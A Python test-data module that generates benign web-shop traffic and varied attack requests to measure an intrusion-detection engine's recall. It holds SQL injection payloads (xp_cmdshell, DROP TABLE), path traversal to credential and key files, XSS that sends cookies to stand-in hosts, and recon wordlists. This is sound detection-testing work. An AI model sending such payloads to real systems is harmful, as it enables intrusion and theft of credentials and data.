# SPDX-License-Identifier: MIT
"""Attack variants and benign scenarios.

Every attack variant is a technique seen in real attacks or produced by
real tools (sqlmap, nikto, gobuster, hydra, iodine/dnscat2, ...). Variants
were NOT filtered to what the current rules can match: evasions that slip
past the engine are part of the point, and attack_variant lets the report
show recall per technique instead of hiding the misses.

Benign scenarios include "hard negatives": legitimate traffic that looks
like an attack to a naive rule (searches containing SQL words, a relative
redirect with "../", users mistyping passwords, an office NAT where many
people share one address, monitoring that pings on a schedule).
"""
import base64
import random
import string
from urllib.parse import quote, quote_plus

# --------------------------------------------------------------------------
# HTTP site model (what the test web server serves)
# --------------------------------------------------------------------------
# A shop with ~2400 products, categories, a blog and help pages. Paths are
# built from word lists so benign traffic covers thousands of distinct URLs,
# the way a real site's logs do.
COLORS = ["black", "white", "red", "blue", "green", "grey", "navy", "beige", "brown", "pink",
          "olive", "teal", "maroon", "cream", "charcoal", "yellow", "orange", "purple"]
ADJ = ["classic", "slim", "oversized", "lightweight", "waterproof", "vintage", "organic", "premium",
       "everyday", "travel", "running", "hiking", "casual", "formal", "wireless", "compact", "cozy",
       "stretch", "quilted", "linen", "wool", "leather", "canvas", "recycled", "padded", "insulated"]
NOUNS = ["shoes", "sneakers", "boots", "jacket", "coat", "hoodie", "t-shirt", "shirt", "jeans", "dress",
         "skirt", "backpack", "bag", "wallet", "belt", "watch", "earbuds", "headphones", "bottle",
         "scarf", "hat", "gloves", "socks", "sweater", "shorts", "sandals", "tote", "duffel", "lamp",
         "mug", "notebook", "charger", "case", "sleeve", "blanket", "pillow", "towel", "umbrella"]
CATEGORIES = ["shoes", "bags", "men", "women", "kids", "accessories", "electronics", "home", "outdoor",
              "sale", "new-arrivals", "travel", "sports", "beauty", "gifts"]
BLOG = ["how-to-choose-running-shoes", "winter-layering-guide", "packing-light", "care-for-leather",
        "sustainable-materials", "gift-ideas", "size-guide-explained", "behind-the-design",
        "summer-lookbook", "commuter-essentials", "trail-checklist", "home-office-setup"]
HELP = ["shipping", "returns", "payment", "warranty", "size-guide", "track-order", "contact", "faq",
        "gift-cards", "accessibility", "privacy", "terms"]
PAGES = ["/", "/products", "/cart", "/checkout", "/account", "/orders", "/login", "/signup",
         "/about", "/contact", "/blog", "/help", "/wishlist", "/stores"]
N_PRODUCTS = 2400
ASSET_HASHES = ["3f9a1c", "b72e04", "e81d5a", "0c44fe"]


def product_slug(pid):
    r = random.Random(pid)
    return f"{r.choice(COLORS)}-{r.choice(ADJ)}-{r.choice(NOUNS)}-{pid}"


def random_page(rng):
    x = rng.random()
    if x < 0.40:
        return f"/product/{product_slug(rng.randint(1, N_PRODUCTS))}"
    if x < 0.62:
        c = rng.choice(CATEGORIES)
        q = []
        if rng.random() < 0.5:
            q.append(f"page={rng.randint(2, 30)}")
        if rng.random() < 0.3:
            q.append("sort=" + rng.choice(["price_asc", "price_desc", "newest", "popular", "rating"]))
        if rng.random() < 0.2:
            q.append("color=" + rng.choice(COLORS))
        return f"/category/{c}" + ("?" + "&".join(q) if q else "")
    if x < 0.72:
        return rng.choice(PAGES)
    if x < 0.82:
        return f"/blog/{rng.choice(BLOG)}" + (f"?ref={rng.choice(['nl', 'tw', 'fb', 'home'])}" if rng.random() < 0.2 else "")
    if x < 0.90:
        return f"/help/{rng.choice(HELP)}"
    return f"/products?page={rng.randint(1, 80)}&limit={rng.choice([24, 48])}"


def random_assets(rng, page, k):
    out = []
    for _ in range(k):
        y = rng.random()
        if y < 0.55:
            pid = rng.randint(1, N_PRODUCTS)
            out.append(f"/static/img/products/{pid}-{rng.choice(['thumb', 'card', 'large'])}.jpg")
        elif y < 0.75:
            h = rng.choice(ASSET_HASHES)
            out.append(rng.choice([f"/static/js/app.{h}.js", f"/static/js/vendor.{h}.js", f"/static/css/app.{h}.css"]))
        elif y < 0.85:
            out.append(f"/static/fonts/inter-{rng.choice(['400', '500', '700'])}.woff2")
        else:
            out.append(f"/static/img/banners/{rng.choice(CATEGORIES)}-{rng.randint(1, 6)}.webp")
    return out


def random_api(rng):
    x = rng.random()
    if x < 0.3:
        return f"/api/v1/products/{rng.randint(1, N_PRODUCTS)}"
    if x < 0.5:
        return f"/api/v1/products?category={rng.choice(CATEGORIES)}&limit={rng.choice([10, 20, 50])}&offset={rng.randint(0, 40) * 10}"
    if x < 0.65:
        return f"/api/v1/stock/{rng.randint(1, N_PRODUCTS)}"
    if x < 0.8:
        return f"/api/v1/recommendations?user={rng.randint(1000, 99999)}&n={rng.choice([4, 8, 12])}"
    if x < 0.9:
        return f"/api/v1/orders/{rng.randint(100000, 999999)}"
    return rng.choice(["/api/v1/cart", "/api/v1/user", "/api/v1/session"])


def missing_path(rng):
    return rng.choice([f"/product/{product_slug(rng.randint(N_PRODUCTS + 1, 4000))}",  # discontinued
                       f"/static/img/products/{rng.randint(N_PRODUCTS + 1, 4000)}-thumb.jpg",
                       "/apple-touch-icon.png", f"/blog/{rng.randint(2015, 2019)}/old-post",
                       "/static/js/app.min.js.map"])


import re as _re
_KNOWN_RE = [_re.compile(p) for p in [
    r"^/product/[a-z-]+-(\d+)$", r"^/category/[a-z-]+$", r"^/blog(/[a-z0-9-]+)?$", r"^/help(/[a-z-]+)?$",
    r"^/static/(img|js|css|fonts)/[A-Za-z0-9._-]+(/[A-Za-z0-9._-]+)?$", r"^/api/v1/[a-z]+(/\d+)?$",
    r"^/(products|search|cart|checkout|account|orders|login|signup|about|contact|wishlist|stores|robots\.txt|sitemap\.xml|healthz|readyz|status)?$",
]]


def is_known(path):
    """Would the shop answer 200 for this path (query string removed)?"""
    if ".." in path or "%" in path or "\\" in path:
        return False
    for rx in _KNOWN_RE:
        m = rx.match(path)
        if m:
            if m.groups() and m.group(1) and m.group(1).isdigit() and int(m.group(1)) > N_PRODUCTS:
                return False
            if path.startswith("/static/img/products/"):
                pid = path.rsplit("/", 1)[1].split("-", 1)[0]
                return pid.isdigit() and int(pid) <= N_PRODUCTS
            return True
    return False


BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-S911B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
    "Mozilla/5.0 (iPad; CPU OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
]
API_UAS = ["python-requests/2.32.3", "okhttp/4.12.0", "Go-http-client/1.1", "axios/1.7.7",
           "curl/8.9.1", "Java/21.0.4", "ShopApp/5.12.1 (iOS 18.1)", "ShopApp/5.11.0 (Android 14)"]
MONITOR_UAS = ["kube-probe/1.31", "Prometheus/2.54.1", "Blackbox-Exporter/0.25.0",
               "UptimeRobot/2.0", "ELB-HealthChecker/2.0"]
CRAWLER_UAS = ["Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
               "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
               "Mozilla/5.0 (compatible; DuckDuckBot-Https/1.1; https://duckduckgo.com/duckduckbot)"]
LANGS = ["en-US,en;q=0.9", "en-GB,en;q=0.9", "en-IN,en;q=0.9,hi;q=0.8", "de-DE,de;q=0.9,en;q=0.8",
         "fr-FR,fr;q=0.9,en;q=0.7", "es-ES,es;q=0.9", "ja-JP,ja;q=0.9,en;q=0.6", "pt-BR,pt;q=0.9,en;q=0.8"]

SEARCH_TYPOS = {"shoes": "shose", "jacket": "jaket", "backpack": "bakpack", "sneakers": "sneekers"}
# Legitimate searches that contain SQL words or quotes (hard negatives).
SEARCH_HARD_NEGATIVES = ["credit union select savings", "union select committee minutes",
                         "o'brien jacket", "rock 'n' roll t-shirt", "kids' shoes",
                         "select union card", "1=1 sticker", "drop table lamp",
                         "men's or women's boots", "union jack select edition", "rock 'n' roll or 1=1 tee"]


def search_phrase(rng):
    parts = []
    if rng.random() < 0.5:
        parts.append(rng.choice(COLORS))
    if rng.random() < 0.6:
        parts.append(rng.choice(ADJ))
    n = rng.choice(NOUNS)
    if rng.random() < 0.05:
        n = SEARCH_TYPOS.get(n, n)
    parts.append(n)
    if rng.random() < 0.2:
        parts.append(rng.choice(["for men", "for women", "for kids", "under 50", "sale", "size 10", "xl"]))
    return " ".join(parts)


def browser_headers(rng, user_seed, referer=None):
    """Headers vary per user (language, session cookie) and per request
    (referer), so request sizes differ like real browser traffic."""
    u = random.Random(user_seed)
    h = {"Accept-Language": u.choice(LANGS),
         "Accept-Encoding": u.choice(["gzip, deflate, br", "gzip, deflate, br, zstd", "gzip, deflate"]),
         "Cookie": f"sid={u.getrandbits(128):032x}; cart={u.randint(0, 9)}" +
                   (f"; consent={u.choice(['all', 'essential'])}" if u.random() < 0.7 else "")}
    if referer:
        h["Referer"] = "https://shop.example.com" + referer
    return h


def http_benign(rng, scenario, user_seed=0):
    """Return a list of request dicts for one benign visit."""
    reqs = []
    if scenario == "normal_browsing":
        ua = random.Random(user_seed).choice(BROWSER_UAS)
        prev = None
        for _ in range(rng.randint(1, 4)):
            page = random_page(rng)
            reqs.append({"method": "GET", "path": page, "ua": ua, "think": rng.uniform(0.5, 4.0),
                         "hdrs": browser_headers(rng, user_seed, prev)})
            for a in random_assets(rng, page, rng.randint(1, 5)):
                reqs.append({"method": "GET", "path": a, "ua": ua, "think": rng.uniform(0.01, 0.15),
                             "hdrs": browser_headers(rng, user_seed, page)})
            if rng.random() < 0.06:
                reqs.append({"method": "GET", "path": missing_path(rng), "ua": ua, "think": 0.05,
                             "hdrs": browser_headers(rng, user_seed, page)})
            prev = page
    elif scenario == "api_client":
        ua = random.Random(user_seed).choice(API_UAS)
        for _ in range(rng.randint(1, 6)):
            reqs.append({"method": "GET", "path": random_api(rng), "ua": ua, "think": rng.uniform(0.05, 1.0),
                         "hdrs": {"Authorization": f"Bearer {random.Random(user_seed).getrandbits(160):040x}"}})
    elif scenario == "search":
        ua = random.Random(user_seed).choice(BROWSER_UAS)
        for _ in range(rng.randint(1, 3)):
            q = quote_plus(search_phrase(rng))
            p = f"/search?q={q}" + (f"&page={rng.randint(2, 5)}" if rng.random() < 0.25 else "")
            reqs.append({"method": "GET", "path": p, "ua": ua, "think": rng.uniform(1.0, 5.0),
                         "hdrs": browser_headers(rng, user_seed, "/")})
    elif scenario == "search_sql_keywords":
        ua = random.Random(user_seed).choice(BROWSER_UAS)
        q = quote_plus(rng.choice(SEARCH_HARD_NEGATIVES))
        reqs.append({"method": "GET", "path": f"/search?q={q}", "ua": ua, "think": 0.5,
                     "hdrs": browser_headers(rng, user_seed, "/")})
    elif scenario == "relative_redirect":
        ua = random.Random(user_seed).choice(BROWSER_UAS)
        nxt = rng.choice(["../account", "../orders", "../../cart", "../wishlist", "../account/settings"])
        reqs.append({"method": "GET", "path": f"/login?next={nxt}", "ua": ua, "think": 0.5,
                     "hdrs": browser_headers(rng, user_seed)})
    elif scenario == "login_form":
        ua = random.Random(user_seed).choice(BROWSER_UAS)
        reqs.append({"method": "GET", "path": "/login", "ua": ua, "think": rng.uniform(2, 8),
                     "hdrs": browser_headers(rng, user_seed, "/")})
        user = rng.choice(USERNAMES)
        pw = account_password(user) if rng.random() < 0.85 else _password(rng)  # some typos
        body = f"username={user}&password={quote(pw)}&csrf={rng.getrandbits(96):024x}"
        reqs.append({"method": "POST", "path": "/login", "ua": ua, "body": body, "think": 0.3,
                     "hdrs": browser_headers(rng, user_seed, "/login")})
    elif scenario == "crawler":
        ua = rng.choice(CRAWLER_UAS)
        for p in ["/robots.txt", "/sitemap.xml"] + [random_page(rng) for _ in range(rng.randint(3, 12))]:
            reqs.append({"method": "GET", "path": p, "ua": ua, "think": rng.uniform(0.5, 2.0)})
    elif scenario == "health_check":
        ua = rng.choice(MONITOR_UAS)
        path = rng.choice(["/healthz", "/readyz", "/livez", "/", "/status", "/api/v1/health",
                           "/api/v1/health?full=1", "/metrics", f"/product/{product_slug(rng.randint(1, 50))}",
                           "/static/js/app." + rng.choice(ASSET_HASHES) + ".js"])
        reqs.append({"method": rng.choice(["GET", "GET", "GET", "HEAD"]), "path": path, "ua": ua, "think": 0})
    else:
        raise ValueError(scenario)
    return reqs


# Hard negatives are kept rare, as in real traffic: about 1 in 170 visits
# searches with SQL words, 1 in 500 follows a relative "../" redirect.
HTTP_BENIGN_MIX = [("normal_browsing", 55), ("api_client", 14), ("search", 11.4),
                   ("search_sql_keywords", 0.6), ("relative_redirect", 0.2),
                   ("login_form", 6), ("crawler", 4), ("health_check", 8)]

# --------------------------------------------------------------------------
# HTTP attacks
# --------------------------------------------------------------------------
# Each variant is a technique; every request is generated with the
# variation real tools and attackers produce (column counts, table names,
# comment styles, whitespace, encodings, parameter names, depths, targets),
# so the same technique rarely repeats byte for byte.
ATTACK_HTTP_UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "curl/8.9.1", "curl/7.88.1",
                   "python-requests/2.32.3", "python-requests/2.28.1", "Go-http-client/1.1",
                   "Wget/1.21.4", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"]
SQLI_TOOL_UAS = ["sqlmap/1.8.11#stable (https://sqlmap.org)", "sqlmap/1.7.2#stable (https://sqlmap.org)",
                 "sqlmap/1.8.4#stable (https://sqlmap.org)"]
INJ_PARAMS = ["id", "pid", "item", "product", "cat", "category", "user", "uid", "q", "query", "search",
              "order", "sort", "dir", "page", "limit", "ref", "type", "lang", "token", "name", "filter", "view"]
INJ_PAGES = ["/products", "/search", "/api/v1/products", "/category/shoes", "/category/sale",
             "/account", "/orders", "/api/v1/stock", "/blog", "/help/track-order"]
TABLES = ["users", "accounts", "admin", "admins", "customers", "orders", "members", "credentials",
          "wp_users", "information_schema.tables", "information_schema.columns", "mysql.user", "pg_shadow",
          "sys.tables", "payments", "sessions"]
COLUMNS_ = ["username", "password", "passwd", "email", "user", "pass", "hash", "login", "card_number",
            "token", "api_key", "table_name", "column_name", "name", "id"]
FUNCS = ["@@version", "version()", "user()", "current_user", "database()", "@@hostname", "system_user()",
         "schema()", "@@datadir"]
CMDS = ["whoami", "id", "hostname", "net user", "ipconfig", "uname -a", "cat /etc/passwd", "dir c:\\"]


def _ws(rng):
    return rng.choice([" "] * 6 + ["/**/", "\t", "\n", "  ", "/*x*/"])


def _case(rng, kw):
    r = rng.random()
    if r < 0.5:
        return kw.upper()
    if r < 0.75:
        return kw.lower()
    return "".join(c.upper() if rng.random() < 0.5 else c.lower() for c in kw)


def _cmt(rng):
    return rng.choice(["--", "-- -", "--+", "#", "/*", ";--", ""])


def _prefix(rng):
    v = rng.choice([str(rng.randint(1, 9999)), "-" + str(rng.randint(1, 999)), "", rng.choice(NOUNS)])
    q = rng.choice(["'", "'", "\"", "')", "\")", "", ")", "'))"])
    return v + q


def _col(rng):
    return rng.choice(["NULL", "NULL", str(rng.randint(1, 30)), rng.choice(FUNCS), rng.choice(COLUMNS_),
                       f"concat({rng.choice(COLUMNS_)},0x3a,{rng.choice(COLUMNS_)})",
                       f"0x{rng.getrandbits(32):08x}", f"char({rng.randint(65, 90)})"])


def sqli_payload(rng, variant):
    W = lambda: _ws(rng)
    K = lambda k: _case(rng, k)
    p = _prefix(rng)
    if variant == "union_based":
        cols = ",".join(_col(rng) for _ in range(rng.randint(1, 12)))
        s = f"{p}{W()}{K('union')}{W()}{K('all') + W() if rng.random() < 0.4 else ''}{K('select')}{W()}{cols}"
        if rng.random() < 0.6:
            s += f"{W()}{K('from')}{W()}{rng.choice(TABLES)}"
            if rng.random() < 0.3:
                s += f"{W()}{K('limit')}{W()}{rng.randint(0, 20)},1"
        return s + _cmt(rng)
    if variant == "tautology":
        a = 1 if rng.random() < 0.55 else rng.randint(2, 99)
        cond = rng.choice([f"{a}={a}", f"'{chr(rng.randint(97, 122))}'='{chr(rng.randint(97, 122))}'",
                           f"{a}={a}", "true", f"{a}<{a + rng.randint(1, 9)}"])
        if cond.startswith("'"):
            c = chr(rng.randint(97, 122))
            cond = f"'{c}'='{c}"
            return f"{p or chr(39)}{W()}{K('or')}{W()}{cond}"
        return f"{p}{W()}{K('or')}{W()}{cond}{_cmt(rng)}"
    if variant == "boolean_blind":
        n = rng.randint(1, 9999)
        k = rng.randint(1, 32)
        c = rng.choice("abcdefghijklmnopqrstuvwxyz0123456789")
        e = rng.choice([f"{n}={n}", f"{n}={n + rng.randint(1, 9)}",
                        f"SUBSTRING({rng.choice(FUNCS)},{k},1)='{c}'",
                        f"ASCII(SUBSTRING((SELECT {rng.choice(COLUMNS_)} FROM {rng.choice(TABLES)} LIMIT 1),{k},1))>{rng.randint(32, 126)}",
                        f"LENGTH({rng.choice(FUNCS)})>{rng.randint(1, 40)}",
                        f"(SELECT COUNT(*) FROM {rng.choice(TABLES)})>{rng.randint(0, 500)}"])
        return f"{p}{W()}{K('and')}{W()}{e}{_cmt(rng)}"
    if variant == "error_based":
        m = f"0x{rng.getrandbits(24):06x}"
        sel = rng.choice(FUNCS + [f"(SELECT {rng.choice(COLUMNS_)} FROM {rng.choice(TABLES)} LIMIT {rng.randint(0, 9)},1)"])
        e = rng.choice([f"extractvalue({rng.randint(1, 9)},concat(0x7e,{sel},{m}))",
                        f"updatexml({rng.randint(1, 9)},concat(0x7e,{sel}),{rng.randint(1, 9)})",
                        f"{rng.randint(1, 9)}=CONVERT(int,({sel}))",
                        f"exp(~(SELECT * FROM (SELECT {sel})x))",
                        f"(SELECT 1 FROM (SELECT COUNT(*),concat({sel},floor(rand(0)*2))x FROM {rng.choice(TABLES)} GROUP BY x)a)"])
        return f"{p}{W()}{K('and')}{W()}{e}{_cmt(rng)}"
    if variant == "time_based":
        t = rng.randint(1, 10)
        e = rng.choice([f"{K('and')}{W()}SLEEP({t})", f"{K('and')}{W()}(SELECT {rng.randint(1, 9999)} FROM (SELECT(SLEEP({t})))x)",
                        f";{W()}SELECT{W()}pg_sleep({t})", f";{W()}WAITFOR{W()}DELAY{W()}'0:0:{t}'",
                        f"{K('and')}{W()}BENCHMARK({t * 1000000},MD5({rng.randint(1, 99)}))",
                        f"{K('and')}{W()}IF({rng.randint(1, 9)}={rng.randint(1, 9)},SLEEP({t}),0)"])
        return f"{p}{W()}{e}{_cmt(rng)}"
    if variant == "stacked_queries":
        t = rng.choice(TABLES[:9])
        e = rng.choice([f"DROP{W()}TABLE{W()}{t}", f"INSERT{W()}INTO{W()}{t}{W()}VALUES('{rng.getrandbits(32):x}','{rng.getrandbits(32):x}')",
                        f"UPDATE{W()}{t}{W()}SET{W()}{rng.choice(COLUMNS_)}='{rng.getrandbits(24):x}'",
                        f"EXEC{W()}xp_cmdshell('{rng.choice(CMDS)}')", f"DELETE{W()}FROM{W()}{t}",
                        f"SHUTDOWN"])
        return f"{p};{W()}{e}{_cmt(rng)}"
    if variant == "comment_obfuscation":
        def split(kw):
            i = rng.randint(1, len(kw) - 1)
            return rng.choice([f"{kw[:i]}/**/{kw[i:]}", f"/*!{rng.choice(['50000', '40100', '50500', ''])}{kw}*/",
                               f"{kw[:i]}/*{rng.getrandbits(16):x}*/{kw[i:]}"])
        cols = ",".join(_col(rng) for _ in range(rng.randint(1, 8)))
        return f"{p}/**/{split(K('union'))}/**/{split(K('select'))}/**/{cols}{_cmt(rng)}"
    raise ValueError(variant)


TRAVERSAL_TARGETS = ["etc/passwd", "etc/shadow", "etc/hosts", "etc/issue", "etc/group", "proc/self/environ",
                     "proc/self/cmdline", "proc/version", "var/log/auth.log", "var/log/nginx/access.log",
                     "root/.ssh/id_rsa", "home/ubuntu/.bash_history", "app/.env", "app/config/database.yml",
                     "var/www/html/wp-config.php", "windows/win.ini", "windows/system32/drivers/etc/hosts",
                     "boot.ini", "inetpub/wwwroot/web.config", "usr/local/etc/php/php.ini"]
TRAVERSAL_PARAMS = ["file", "page", "template", "doc", "path", "download", "include", "dir", "folder",
                    "img", "image", "filename", "load", "read", "lang", "style", "view", "src"]
TRAVERSAL_ENDPOINTS = ["/download", "/view", "/files", "/static", "/image", "/export", "/preview",
                       "/attachment", "/render", "/api/v1/files"]


def traversal_payload(rng, variant):
    depth = rng.randint(2, 10)
    target = rng.choice(TRAVERSAL_TARGETS)
    seps = {"dotdot_plain": ("..", "/"), "url_encoded": (rng.choice(["%2e%2e", "%2E%2E", "..", "%2e."]), rng.choice(["%2f", "%2F", "/"])),
            "double_encoded": (rng.choice(["%252e%252e", "%252E%252E", ".."]), rng.choice(["%252f", "%252F"])),
            "overlong_utf8": (rng.choice(["%c0%ae%c0%ae", ".."]), rng.choice(["%c0%af", "%e0%80%af", "%c1%9c"])),
            "backslash": ("..", rng.choice(["%5c", "%5C", "\\"])),
            "null_byte": ("..", "/"),
            "nested_dotdot": (rng.choice(["....", "...."]), rng.choice(["//", "/./", "\\/"]))}
    if variant == "absolute_path":
        val = rng.choice(["/", "file:///", "C:\\", "c:/"]) + target
    else:
        d, s = seps[variant]
        if variant == "nested_dotdot" and s == "/./":
            d = "..."
        enc_t = target.replace("/", s) if variant in ("url_encoded", "double_encoded", "overlong_utf8", "backslash") and rng.random() < 0.5 else target
        val = (d + s) * depth + enc_t
        if variant == "null_byte":
            val += rng.choice(["%00", "%00.jpg", "%00.png", "%00.html", "\\0"])
    val = val.replace("\\", "%5c")
    if rng.random() < 0.5:
        return f"{rng.choice(TRAVERSAL_ENDPOINTS)}?{rng.choice(TRAVERSAL_PARAMS)}={val}"
    return f"{rng.choice(TRAVERSAL_ENDPOINTS)}/{val.lstrip('/')}"


XSS_TAGS = ["img", "svg", "body", "iframe", "details", "video", "audio", "input", "marquee", "object", "embed", "a"]
XSS_EVENTS = ["onerror", "onload", "onfocus", "ontoggle", "onmouseover", "onclick", "onbegin", "onanimationstart",
              "onpointerenter", "onauxclick"]


def _js(rng):
    n = rng.randint(1, 9999)
    return rng.choice([f"alert({n})", f"prompt({n})", f"confirm({n})", "alert(document.cookie)",
                       "alert(document.domain)", f"fetch('//x{rng.getrandbits(20):x}.example/?c='+document.cookie)",
                       f"document.location='//e{rng.getrandbits(16):x}.example/'+document.cookie",
                       f"new Image().src='//c{rng.getrandbits(16):x}.example/?'+localStorage.token",
                       f"eval(atob('{base64.b64encode(f'alert({n})'.encode()).decode()}'))"])


def xss_payload(rng, variant):
    js = _js(rng)
    if variant == "script_tag":
        t = _case(rng, "script")
        return rng.choice([f"<{t}>{js}</{t}>", f"\"><{t}>{js}</{t}>", f"'><{t}>{js}</{t}>",
                           f"<{t} src=//s{rng.getrandbits(16):x}.example/x.js></{t}>", f"</title><{t}>{js}</{t}>"])
    if variant == "event_handler":
        tag, ev = rng.choice(XSS_TAGS), rng.choice(XSS_EVENTS)
        attr = rng.choice(["src=x", "", "autofocus", "open", f"id=x{rng.randint(1, 99)}", "tabindex=1"])
        lead = rng.choice(["", "\">", "'>", "\" ", "' "])
        return f"{lead}<{_case(rng, tag)} {attr} {ev}={js}>"
    if variant == "svg_payload":
        return rng.choice([f"<svg/onload={js}>", f"<svg><animate onbegin={js} attributeName=x dur=1s>",
                           f"<svg><script>{js}</script></svg>", f"<svg><a xlink:href=\"javascript:{js}\"><text x=20 y=20>x</text></a></svg>",
                           f"<svg onload={js}//"])
    if variant == "javascript_uri":
        s = _case(rng, "javascript")
        return rng.choice([f"{s}:{js}", f"{s}&#58;{js}", f"{s}%3A{js}", f" {s}:{js}", f"java%0ascript:{js}"])
    if variant == "polyglot":
        return rng.choice([
            f"jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk={js} )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd={js}//>\\x3e",
            f"'\"--></style></script><svg onload={js}>",
            f"\"'><img src=x onerror={js}><!--",
            f"<!--<img src=\"--><img src=x onerror={js}//\">"])
    raise ValueError(variant)


XSS_PARAMS = ["q", "comment", "name", "msg", "message", "redirect", "search", "title", "body", "callback",
              "return", "next", "url", "text", "review", "subject"]
XSS_PAGES = ["/search", "/blog", "/contact", "/help/contact", "/account", "/product/review", "/feedback"]

RECON_PATHS = ["/admin", "/admin/login", "/wp-login.php", "/wp-admin/", "/.git/config", "/.git/HEAD", "/.env",
               "/.env.local", "/.env.production", "/phpmyadmin/", "/server-status", "/backup.zip", "/backup.sql",
               "/config.php.bak", "/.aws/credentials", "/.DS_Store", "/api/swagger.json", "/swagger-ui.html",
               "/actuator/env", "/actuator/health", "/console", "/.svn/entries", "/web.config", "/xmlrpc.php",
               "/cgi-bin/test.cgi", "/old/", "/test/", "/dev/", "/staging/", "/db/", "/uploads/", "/tmp/",
               "/install.php", "/.htaccess", "/.htpasswd", "/id_rsa", "/composer.json", "/package.json",
               "/docker-compose.yml", "/Dockerfile", "/.vscode/settings.json", "/graphql", "/jenkins/",
               "/solr/", "/manager/html", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"]
RECON_UAS = {
    "gobuster": "gobuster/3.6",
    "nikto": "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:{n:06d})",
    "wpscan": "WPScan v3.8.27 (https://wpscan.com/wordpress-security-scanner)",
    "dirbuster": "DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)",
    "nuclei": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36 Nuclei",
    "ffuf_browser_ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
}
RECON_WORDS = ["admin", "administrator", "backup", "backups", "old", "new", "test", "testing", "dev", "devel",
               "api", "v1", "v2", "v3", "private", "secret", "config", "configs", "conf", "logs", "log", "db",
               "database", "data", "files", "images", "img", "upload", "uploads", "portal", "panel", "manage",
               "manager", "login", "user", "users", "account", "accounts", "billing", "internal", "debug",
               "static", "assets", "cache", "tmp", "temp", "archive", "dump", "export", "import", "cron",
               "scripts", "src", "lib", "include", "includes", "app", "apps", "service", "services", "status",
               "health", "metrics", "monitor", "server", "web", "www", "site", "home", "main", "core", "system"]
RECON_EXTS = ["", "", "", "/", ".php", ".bak", ".old", ".zip", ".tar.gz", ".txt", ".json", ".xml", ".sql",
              ".asp", ".aspx", ".jsp", ".html", ".log", ".conf", ".swp", "~"]


def _wordlist(rng, n):
    out = list(RECON_PATHS)
    rng.shuffle(out)
    out = out[:rng.randint(10, len(out))]
    seen = set(out)
    while len(out) < n:
        p = "/" + rng.choice(RECON_WORDS)
        if rng.random() < 0.35:
            p += rng.choice(["_", "-", "/", ""]) + rng.choice(RECON_WORDS)
        if rng.random() < 0.15:
            p += str(rng.choice([1, 2, 3, 2019, 2020, 2021, 2022, 2023, 2024]))
        p += rng.choice(RECON_EXTS)
        if p not in seen:
            seen.add(p)
            out.append(p)
    rng.shuffle(out)
    return out[:n]


def http_attack(rng, label, variant, n):
    """Return a list of n request dicts for one attack incident."""
    reqs = []
    if label == "sql_injection":
        ua = rng.choice(SQLI_TOOL_UAS + ATTACK_HTTP_UAS)
        params = rng.sample(INJ_PARAMS, rng.randint(2, 6))   # one attacker probes a few parameters
        pages = rng.sample(INJ_PAGES, rng.randint(1, 4))
        for _ in range(n):
            param, page = rng.choice(params), rng.choice(pages)
            if variant == "double_encoded":
                raw = sqli_payload(rng, rng.choice(["union_based", "tautology"]))
                reqs.append({"method": "GET", "path": f"{page}?{param}={quote(quote(raw, safe=''), safe='')}", "ua": ua})
            elif variant == "post_body":
                raw = sqli_payload(rng, rng.choice(["union_based", "tautology", "boolean_blind"]))
                field = rng.choice(["username", "password", "email"])
                other = "password" if field != "password" else "username"
                body = f"{field}={quote(raw, safe='')}&{other}={rng.getrandbits(32):x}"
                reqs.append({"method": "POST", "path": rng.choice(["/login", "/api/v1/login", "/account/reset"]), "ua": ua, "body": body})
            else:
                raw = sqli_payload(rng, variant)
                extra = f"&{rng.choice(['page', 'sort', 'lang'])}={rng.randint(1, 9)}" if rng.random() < 0.3 else ""
                reqs.append({"method": "GET", "path": f"{page}?{param}={quote(raw, safe='')}{extra}", "ua": ua})
    elif label == "path_traversal":
        ua = rng.choice(ATTACK_HTTP_UAS)
        for _ in range(n):
            reqs.append({"method": "GET", "path": traversal_payload(rng, variant), "ua": ua})
